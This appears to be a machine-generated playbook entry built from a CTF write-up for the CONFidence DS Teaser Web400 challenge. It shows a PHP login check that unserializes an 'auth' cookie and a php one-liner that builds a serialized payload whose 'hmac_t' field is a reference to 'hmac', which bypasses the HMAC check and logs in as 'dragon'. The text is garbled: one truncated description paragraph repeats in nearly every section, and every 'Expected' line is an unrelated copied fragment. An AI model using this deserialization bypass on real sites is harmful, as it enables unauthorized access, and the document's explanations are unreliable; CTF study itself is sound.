# CONFidence DS CTF Teaser: Web400

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A3F4769A40B088C3`
> Repository: ctfs/write-ups-2014
> Original path: confidence-ds-ctf-teaser/web400/README.md
> Source: https://github.com/ctfs/write-ups-2014/blob/b02bcbb2737907dd0aa39c5d4df1d1e270958f54/confidence-ds-ctf-teaser/web400/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `deserialization`
**Platform:** Confidence Ds CTF Teaser
**Difficulty:** 

## Description

The website says: You're not logged in. Welcome to our new security system. You can try the demo version of the script here. For sure you'll be pleased. Use below credentials to try out our unbreakable message system: « guest:guest » We'll be looking forward your order. Logging in with username guest and password guest, we get another message: You're logged in as guest! Source code of our newest system is available here: « demo.zip &raquo; Unzipping this demo.zip file reveals some parts of the website’s source code. database.php contains the following: The first item checks out – 084e0343a0486ff05530df6c705c8bb4 is the MD5 hash of guest, the password for the guest account we just used to log

## Concept

The website says: You're not logged in. Welcome to our new security system. You can try the demo version of the script here. For sure you'll be pleased. Use below credentials to try out our unbreakable message system: « guest:guest » We'll be looking forward your order. Logging in with username guest and password guest, we get another message: You're logged in as guest! Source code of our newest system is available here: « demo.zip &raquo; Unzipping this demo.zip file reveals some parts of the website’s source code. database.php contains the following: The first item checks out – 084e0343a0486ff05530df6c705c8bb4 is the MD5 hash of guest, the password for the guest account we just used to log

## Objective

Reproduce the documented solution for CONFidence DS CTF Teaser: Web400 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Write-up
- Write-up (command 2)
- Write-up (command 3)

## Tools

curl, file

## Phases

### analysis: Write-up

The website says: You're not logged in. Welcome to our new security system. You can try the demo version of the script here. For sure you'll be pleased. Use below credentials to try out our unbreakable message system: « guest:guest » We'll be looking forward your order. Logging in with username guest and password guest, we get another message: You're logged in as guest! Source code of our newest system is available here: « demo.zip &raquo; Unzipping this demo.zip file reveals some parts of the w

```php
'guest',
    'password' => '084e0343a0486ff05530df6c705c8bb4',
    'secret_message' =>
    'ae7d55f7e2af728e7408d50677324732bca66dbd49f7b5f02956a0cc948648c715c6e988c8a178ba0b3b7aea83911b4ba8560831af16bfc8c6aa0f30f94c4fd5013b63d44364ea6f365cf059a3c8f8a6887944152af1de6e187248595ab9956a7479890a5e6ed4e95ff7e136b54030f8c239b33d042f5811f76af989ef0bd09e2b0a5619179f9ec2790f3a89f249769a207619d3b4c8c7384d91429ed07820206fcd127dc6cb873bb19395eaa385799fda5cf3e8ff6d094a6c7a8cb385320083ce2494800b1195a727b2e0ebf3f88e9a3220600ca024d5ebdbd680b3e13c660a'
  ),

  array(
    'username' => 'dragon',
    'password' => '[put md5 of your secret password here]',
    'secret_message' =>
    '[order the full version of the script to get encryption module]'
  )

);
```

**Expected:** reveals some parts of the website’s source code.

### analysis: Write-up (command 2)

The website says: You're not logged in. Welcome to our new security system. You can try the demo version of the script here. For sure you'll be pleased. Use below credentials to try out our unbreakable message system: « guest:guest » We'll be looking forward your order. Logging in with username guest and password guest, we get another message: You're logged in as guest! Source code of our newest system is available here: « demo.zip &raquo; Unzipping this demo.zip file reveals some parts of the w

```php
$auth = $_COOKIE['auth'];
if(get_magic_quotes_gpc())
  $auth = stripslashes($auth);
$auth = unserialize($auth);

if(!is_array($auth))
  return false;

$auth['hmac_t'] = sha1(sha1($auth['username'].$auth['hmac_t'].$auth['password']).$secret_salt);

if($auth['hmac_t'] !== $auth['hmac'])
  return false;
```

**Expected:** reveals some parts of the website’s source code.

### analysis: Write-up (command 3)

The website says: You're not logged in. Welcome to our new security system. You can try the demo version of the script here. For sure you'll be pleased. Use below credentials to try out our unbreakable message system: « guest:guest » We'll be looking forward your order. Logging in with username guest and password guest, we get another message: You're logged in as guest! Source code of our newest system is available here: « demo.zip &raquo; Unzipping this demo.zip file reveals some parts of the w

```bash
php -r '$a = array("username" => "dragon", "password" => "???", "hmac" => "https://github.com/ctfs/write-ups"); $a["hmac_t"] = &$a["hmac"]; echo urlencode(serialize($a)) . "\n";'
a%3A4%3A%7Bs%3A8%3A%22username%22%3Bs%3A6%3A%22dragon%22%3Bs%3A8%3A%22password%22%3Bs%3A3%3A%22%3F%3F%3F%22%3Bs%3A4%3A%22hmac%22%3Bs%3A33%3A%22https%3A%2F%2Fgithub.com%2Fctfs%2Fwrite-ups%22%3Bs%3A6%3A%22hmac_t%22%3BR%3A4%3B%7D
```

**Expected:** reveals some parts of the website’s source code.

## Source

- Repository: `ctfs/write-ups-2014`
- Path: `confidence-ds-ctf-teaser/web400/README.md`
- Commit: `b02bcbb2737907dd0aa39c5d4df1d1e270958f54`
- URL: https://github.com/ctfs/write-ups-2014/blob/b02bcbb2737907dd0aa39c5d4df1d1e270958f54/confidence-ds-ctf-teaser/web400/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
